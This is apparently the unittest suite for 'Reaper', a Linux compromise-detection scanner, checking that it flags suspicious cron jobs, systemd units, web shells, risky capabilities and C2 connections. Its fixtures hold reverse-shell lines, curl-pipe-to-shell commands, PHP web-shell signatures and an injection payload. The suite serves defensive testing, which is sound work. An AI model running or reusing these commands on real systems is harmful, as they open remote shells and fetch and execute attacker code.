"""Tests for Reaper. Needs Linux, bash and Python 3, with nothing to install.

Run from the repo root: python3 -m unittest discover -s tests -v

Each test works on a temporary copy. System paths point at fixture files and
commands such as ss and ps are replaced, so the host is not scanned.
"""

import json
import re
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
SYSTEM_PATHS = re.compile(r"(?<![\w/}.*])/(etc|var|home|root|usr/share|usr/lib|lib|srv|opt|tmp|dev/shm)(?=[/\s\"';)]|$)")


class ReaperTest(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.app = Path(temp.name) / "app"
        self.root = Path(temp.name) / "root"
        self.root.mkdir()
        self.redirected = set()
        for folder in ("modules", "tools", "iocs"):
            shutil.copytree(REPO / folder, self.app / folder)
        shutil.copy(REPO / "reaper.sh", self.app)
        for script in self.app.rglob("*.sh"):
            script.write_bytes(script.read_bytes().replace(b"\r\n", b"\n"))

    def fixture(self, path, text, mode=0o644):
        target = self.root / path.lstrip("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text)
        target.chmod(mode)
        return target

    def redirect(self, script):
        """Point a script's absolute system paths at the fixture folder."""
        path = self.app / script
        if script in self.redirected:
            return
        self.redirected.add(script)
        path.write_text(SYSTEM_PATHS.sub(lambda m: f"{self.root}{m.group(0)}", path.read_text()))

    def bash(self, body, source=True):
        prefix = 'source "$1/reaper.sh"\n' if source else ""
        return subprocess.run(
            ["bash", "-c", prefix + body, "test", str(self.app)],
            capture_output=True, text=True, errors="replace", timeout=30,
        )

    def run_module(self, name, stubs=""):
        self.redirect(f"modules/{name}.sh")
        result = self.bash(f"{stubs}\nrun_{name}\necho MODULE_FINISHED")
        self.assertNotIn("command not found", result.stderr)
        return result

    def findings(self):
        reports = list((self.app / "reports").glob("*.json"))
        self.assertEqual(len(reports), 1)
        return json.loads(reports[0].read_text())["findings"]


class ReportTests(ReaperTest):
    def test_scripts_have_valid_syntax(self):
        for script in self.app.rglob("*.sh"):
            with self.subTest(script=script.name):
                result = subprocess.run(["bash", "-n", str(script)], capture_output=True, text=True)
                self.assertEqual(result.returncode, 0, result.stderr)

    def test_help_exits_cleanly(self):
        result = subprocess.run(
            ["bash", str(self.app / "reaper.sh"), "--help"], capture_output=True, text=True, timeout=30
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("--triage", result.stdout)

    def test_new_report_is_valid_json(self):
        self.bash("true")
        self.assertEqual(self.findings(), [])

    def test_finding_is_saved_to_json(self):
        self.bash('print_finding HIGH "example finding"')
        saved = self.findings()
        self.assertEqual([(f["severity"], f["description"]) for f in saved], [("HIGH", "example finding")])

    def test_text_report_has_no_colour_codes(self):
        self.bash('print_finding HIGH "example finding"')
        text = next((self.app / "reports").glob("*.txt")).read_text()
        self.assertIn("[HIGH] example finding", text)
        self.assertNotIn("\x1b", text)

    def test_every_finding_is_saved_to_json(self):
        self.bash('print_finding HIGH one\nprint_finding LOW two\nprint_finding LOW three')
        self.assertEqual([f["description"] for f in self.findings()], ["one", "two", "three"])

    def test_finding_with_a_quote_is_saved_to_json(self):
        self.bash('print_finding HIGH "file named it\'s.php"')
        self.assertEqual([f["description"] for f in self.findings()], ["file named it's.php"])

    def test_special_characters_survive_in_json(self):
        result = self.bash(r"""print_finding HIGH 'C:\dir "quoted" $HOME `id` & done'""")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.findings()[0]["description"], r'C:\dir "quoted" $HOME `id` & done')

    def test_invalid_bytes_do_not_break_the_json_report(self):
        self.bash(r"""print_finding HIGH $'bad\xff\x01\nname'
print_finding LOW next""")
        self.assertEqual([f["description"] for f in self.findings()], ["bad name", "next"])

    def test_finding_text_is_never_run_as_code(self):
        marker = self.root / "executed"
        payload = f"x' + str(open('{marker}', 'w')) + '"
        self.bash(f'print_finding HIGH "{payload}"')
        self.assertFalse(marker.exists(), "text from a finding was executed as Python")


class AuthTests(ReaperTest):
    def log(self, *attempts):
        lines = [
            f"Jan 1 00:00:00 host sshd[1]: Failed password for root from {ip} port 5000 ssh2\n"
            for ip, count in attempts for _ in range(count)
        ]
        self.fixture("/var/log/auth.log", "".join(lines))

    def test_failed_login_severity_thresholds(self):
        self.log(("192.0.2.1", 100), ("192.0.2.2", 99), ("192.0.2.3", 20), ("192.0.2.4", 19))
        output = self.run_module("auth_analysis").stdout
        self.assertRegex(output, r"\[CRITICAL\].*192\.0\.2\.1 \(100")
        self.assertRegex(output, r"\[HIGH\].*192\.0\.2\.2 \(99")
        self.assertRegex(output, r"\[HIGH\].*192\.0\.2\.3 \(20")
        self.assertRegex(output, r"\[MEDIUM\].*192\.0\.2\.4 \(19")

    def test_clean_log_has_no_failed_logins(self):
        self.fixture("/var/log/auth.log", "Jan 1 00:00:00 host sshd[1]: Server listening\n")
        self.assertIn("No failed SSH login attempts", self.run_module("auth_analysis").stdout)

    def test_missing_log_does_not_stop_the_module(self):
        output = self.run_module("auth_analysis").stdout
        self.assertIn("not found or not readable", output)
        self.assertIn("MODULE_FINISHED", output)

    def test_passwordless_sudo_is_reported_and_comments_are_not(self):
        self.fixture("/etc/sudoers", "# bob ALL=(ALL) NOPASSWD: ALL\n")
        self.fixture("/etc/sudoers.d/deploy", "deploy ALL=(ALL) NOPASSWD: ALL\n")
        output = self.run_module("auth_analysis").stdout
        self.assertIn("-> deploy ALL", output)
        self.assertNotIn("-> # bob", output)

    def test_authorized_keys_permissions(self):
        home = self.root / "home/alice"
        self.fixture("/home/alice/.ssh/authorized_keys", "ssh-ed25519 EXAMPLE\n", 0o644)
        self.fixture("/etc/passwd", f"alice:x:1000:1000::{home}:/bin/bash\n")
        self.assertIn("unsafe permissions: 644", self.run_module("auth_analysis").stdout)


class PersistenceTests(ReaperTest):
    def test_suspicious_cron_entry_is_reported(self):
        self.fixture("/etc/cron.d/job", "* * * * * root curl http://example.invalid/x\n")
        self.assertIn("Suspicious crontab entry", self.run_module("persistence_detection").stdout)

    def test_ordinary_and_commented_cron_entries_are_ignored(self):
        self.fixture("/etc/cron.d/job", "# curl http://example.invalid\n0 1 * * * root /usr/bin/backup\n")
        self.assertIn("No suspicious cron entries", self.run_module("persistence_detection").stdout)

    def test_systemd_unit_running_from_temp_folder_is_reported(self):
        self.fixture("/etc/systemd/system/bad.service", "[Service]\nExecStart=/dev/shm/agent\n")
        self.assertIn("Suspicious systemd service", self.run_module("persistence_detection").stdout)

    def test_cron_reverse_shells_are_reported_and_normal_jobs_are_not(self):
        for command, expected in (
            ("/usr/bin/nc 203.0.113.5 4444 -e /bin/sh", True), ("nc 203.0.113.5 4444", True),
            ("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", True), ("/bin/sh -i", True),
            ("/usr/bin/rsync -a /home /backup", False), ("ssh -i /root/key backup@example.invalid", False),
            ("/usr/bin/backup >/dev/null 2>&1", False),
        ):
            with self.subTest(command=command):
                self.fixture("/etc/cron.d/job", f"* * * * * root {command}\n")
                output = self.run_module("persistence_detection").stdout
                self.assertEqual("Suspicious crontab entry" in output, expected)

    def unit_is_reported(self, exec_line):
        self.fixture("/etc/systemd/system/test.service", f"[Service]\n{exec_line}\n")
        return "Suspicious systemd service" in self.run_module("persistence_detection").stdout

    def test_attacker_systemd_units_are_reported(self):
        for command in (
            "/usr/bin/nc 203.0.113.5 4444", "/bin/sh -c 'curl http://example.invalid/x | sh'",
            "/bin/bash -i", "/bin/bash -c 'exec 3<>/dev/tcp/203.0.113.5/4444'", "/var/tmp/agent", "/tmp/agent",
        ):
            with self.subTest(command=command):
                self.assertTrue(self.unit_is_reported(f"ExecStart={command}"))

    def test_standard_ubuntu_units_are_not_reported(self):
        for command in (
            "!!/usr/lib/systemd/systemd-timesyncd", "/usr/bin/rsync --daemon --no-detach",
            "/usr/bin/kmod static-nodes --format=tmpfiles --output=/run/tmpfiles.d/static-nodes.conf",
            "-/usr/lib/systemd/systemd-sulogin-shell emergency",
        ):
            with self.subTest(command=command):
                self.assertFalse(self.unit_is_reported(f"ExecStart={command}"))

    def test_unit_is_reported_once_when_lib_links_to_usr_lib(self):
        self.fixture("/usr/lib/systemd/system/bad.service", "[Service]\nExecStart=/tmp/agent\n")
        (self.root / "lib").symlink_to(self.root / "usr/lib")
        self.assertEqual(self.run_module("persistence_detection").stdout.count("Suspicious systemd service"), 1)

    def test_profile_functions_are_not_reported(self):
        self.fixture("/etc/profile.d/ok.sh", "function sync_once { true; }\n")
        self.assertIn("No suspicious global shell profile", self.run_module("persistence_detection").stdout)

    def test_profile_download_is_reported(self):
        self.fixture("/etc/profile.d/bad.sh", "curl -s http://example.invalid/x | bash\n")
        self.assertIn("Potential persistence hook", self.run_module("persistence_detection").stdout)


class SystemInfoTests(ReaperTest):
    def blank_accounts(self, shadow):
        self.fixture("/etc/shadow", shadow)
        return self.run_module("system_info").stdout

    def test_blank_password_is_reported(self):
        self.assertIn("blank passwords in shadow: guest", self.blank_accounts("root:*:1::::::\nguest::1::::::\n"))

    def test_locked_accounts_are_not_reported(self):
        self.assertIn("No accounts with blank", self.blank_accounts("root:*:1::::::\nbin:!:1::::::\nme:!!:1::::::\n"))


class MalwareTests(ReaperTest):
    STUBS = "ps() { :; }"

    def scan(self, name, content):
        self.fixture(f"/var/www/{name}", content)
        return self.run_module("malware_ioc", self.STUBS).stdout

    def test_suspicious_filename_is_reported(self):
        self.assertIn("Web shell-like filename", self.scan("c99.php", "<?php ?>"))

    def test_eval_signature_is_reported(self):
        self.assertIn("signature matched", self.scan("index.php", "<?php eval(base64_decode($x)); ?>"))

    def test_clean_page_is_not_reported(self):
        self.assertIn("No web shells", self.scan("index.php", "<?php echo 'hello'; ?>"))

    def test_each_web_shell_is_reported_once(self):
        self.assertEqual(self.scan("html/c99.php", "<?php ?>").count("filename detected"), 1)

    def test_exec_signature_is_reported(self):
        self.assertIn("signature matched", self.scan("index.php", "<?php exec($_GET['x']); ?>"))


class PrivilegeTests(ReaperTest):
    def test_suid_match_does_not_stop_the_scan(self):
        binary = self.fixture("/fake/find", "", 0o4755)
        stubs = (
            "getcap() { :; }\ngetent() { :; }\n"
            f'which() {{ if [ "$1" = find ]; then echo "{binary}"; else return 1; fi; }}'
        )
        output = self.run_module("privesc_analysis", stubs).stdout
        self.assertIn("GTFOBins SUID binary detected", output)
        self.assertIn("MODULE_FINISHED", output)


SS_HEADER = "State Recv-Q Send-Q Local Address:Port Peer Address:Port Process"


def ss_stub(peer):
    return f"ss() {{ printf '%s\\n' '{SS_HEADER}' 'ESTAB 0 0 192.0.2.10:50000 {peer}'; }}"


class CapabilityTests(ReaperTest):
    def is_reported(self, line):
        stubs = f"getcap() {{ echo '{line}'; }}\ngetent() {{ :; }}\nwhich() {{ return 1; }}"
        return "can lead to root" in self.run_module("privesc_analysis", stubs).stdout

    def test_only_risky_capabilities_are_reported(self):
        for line, expected in (
            ("/opt/tool cap_setuid=ep", True), ("/usr/bin/python3 cap_sys_admin,cap_net_raw=eip", True),
            ("/usr/bin/ping cap_net_raw=ep", False), ("/usr/bin/newuidmap cap_setuid=ep", False),
        ):
            with self.subTest(line=line):
                self.assertEqual(self.is_reported(line), expected)


class IntegrityTests(ReaperTest):
    def is_reported(self, tool, line):
        hide = "dpkg" if tool == "rpm" else "rpm"
        stubs = (
            f'command() {{ case "$2" in {tool}) return 0;; {hide}) return 1;; esac; builtin command "$@"; }}\n'
            f"{tool}() {{ echo '{line}'; return 1; }}"
        )
        return "Modified system utility" in self.run_module("rootkit_check", stubs).stdout

    def test_changed_system_binaries_are_reported(self):
        self.assertTrue(self.is_reported("dpkg", "??5??????   /usr/bin/w"))
        self.assertTrue(self.is_reported("rpm", "S.5....T.    /usr/bin/w"))
        self.assertTrue(self.is_reported("rpm", "missing     /usr/bin/w"))

    def test_other_changes_are_not_reported(self):
        self.assertFalse(self.is_reported("dpkg", "??5?????? c /etc/login.defs"))
        self.assertFalse(self.is_reported("rpm", ".......T.    /usr/bin/w"))


class NetworkTests(ReaperTest):
    def hunt(self, listed, peer):
        (self.app / "iocs/malicious_ips.txt").write_text(f"# comment\n{listed}\n")
        return self.run_module("ioc_hunt", ss_stub(peer))

    def test_unlisted_ip_is_not_reported(self):
        self.assertNotIn("[CRITICAL]", self.hunt("203.0.113.5", "198.51.100.7:443").stdout)

    def test_listed_ip_is_reported(self):
        self.assertIn("C2 IP: 203.0.113.5", self.hunt("203.0.113.5", "203.0.113.5:443").stdout)

    def test_listed_ipv6_address_is_reported(self):
        self.assertIn("C2 IP: 2001:db8::5", self.hunt("2001:db8::5", "[2001:db8::5]:443").stdout)

    def test_longer_port_number_is_not_an_attacker_port(self):
        stubs = ss_stub("203.0.113.5:44440") + "\nip() { :; }"
        self.assertNotIn("offensive/attacker ports", self.run_module("network_forensics", stubs).stdout)

    def test_common_attacker_port_is_reported(self):
        stubs = ss_stub("203.0.113.5:4444") + "\nip() { :; }"
        self.assertIn("offensive/attacker ports", self.run_module("network_forensics", stubs).stdout)

    def shell_is_reported(self, line, netstat=False):
        stubs = f"ip() {{ :; }}\nss() {{ echo '{line}'; }}"
        if netstat:
            stubs = (
                'command() { [ "$2" = ss ] && return 1; builtin command "$@"; }\n'
                f"ip() {{ :; }}\nnetstat() {{ echo '{line}'; }}"
            )
        return "shell or interpreter" in self.run_module("network_forensics", stubs).stdout

    def test_only_shell_processes_are_reported(self):
        for name, expected in (
            ("bash", True), ("sh", True), ("nc", True), ("nc.openbsd", True), ("python3.12", True),
            ("sshd", False), ("ssh", False), ("rsync", False), ("systemd-resolve", False),
        ):
            with self.subTest(name=name):
                ss_line = f'ESTAB 0 0 192.0.2.10:22 198.51.100.7:50000 users:(("{name}",pid=7,fd=3))'
                netstat_line = f"tcp 0 0 192.0.2.10:22 198.51.100.7:50000 ESTABLISHED 7/{name}"
                self.assertEqual(self.shell_is_reported(ss_line), expected)
                self.assertEqual(self.shell_is_reported(netstat_line, netstat=True), expected)

    def netstat_hunt(self, listed, peer):
        (self.app / "iocs/malicious_ips.txt").write_text(f"{listed}\n")
        # Hide ss so the module falls back to netstat.
        stubs = (
            'command() { [ "$2" = ss ] && return 1; builtin command "$@"; }\n'
            f"netstat() {{ echo 'tcp 0 0 192.0.2.10:50000 {peer} ESTABLISHED'; }}"
        )
        return self.run_module("ioc_hunt", stubs)

    def test_listed_ip_is_reported_with_netstat(self):
        self.assertIn("C2 IP: 203.0.113.5", self.netstat_hunt("203.0.113.5", "203.0.113.5:443").stdout)

    def test_ip_that_is_part_of_a_listed_ip_is_not_reported(self):
        self.assertNotIn("[CRITICAL]", self.netstat_hunt("203.0.113.55", "203.0.113.5:443").stdout)

    def test_ip_match_does_not_stop_the_scan(self):
        result = self.netstat_hunt("203.0.113.5", "203.0.113.5:443")
        self.assertIn("MODULE_FINISHED", result.stdout)


class TriageTests(ReaperTest):
    def triage(self, passwd, peer="198.51.100.7:443"):
        self.redirect("tools/quick_triage.sh")
        stubs = f"getent() {{ printf '%s\\n' {passwd}; }}\nfind() {{ :; }}\n{ss_stub(peer)}\n"
        return self.bash(stubs + 'source "$1/tools/quick_triage.sh"', source=False)

    def test_normal_system_completes(self):
        result = self.triage("root:x:0:0::/root:/bin/bash")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("Only root has UID 0", result.stdout)
        self.assertIn("TRIAGE_END", result.stdout)

    def test_second_uid_zero_account_is_critical(self):
        output = self.triage("root:x:0:0::/root:/bin/bash extra:x:0:0::/home/extra:/bin/bash").stdout
        self.assertRegex(output, r"\[CRITICAL\] \[ACCOUNTS\].*root extra")

    def test_preload_hook_is_critical(self):
        self.fixture("/etc/ld.so.preload", "/usr/local/lib/hook.so\n")
        self.assertIn("preload hook is active", self.triage("root:x:0:0::/root:/bin/bash").stdout)

    def test_common_attacker_port_is_reported(self):
        output = self.triage("root:x:0:0::/root:/bin/bash", "203.0.113.5:4444").stdout
        self.assertIn("suspicious hacker ports", output)


if __name__ == "__main__":
    unittest.main()
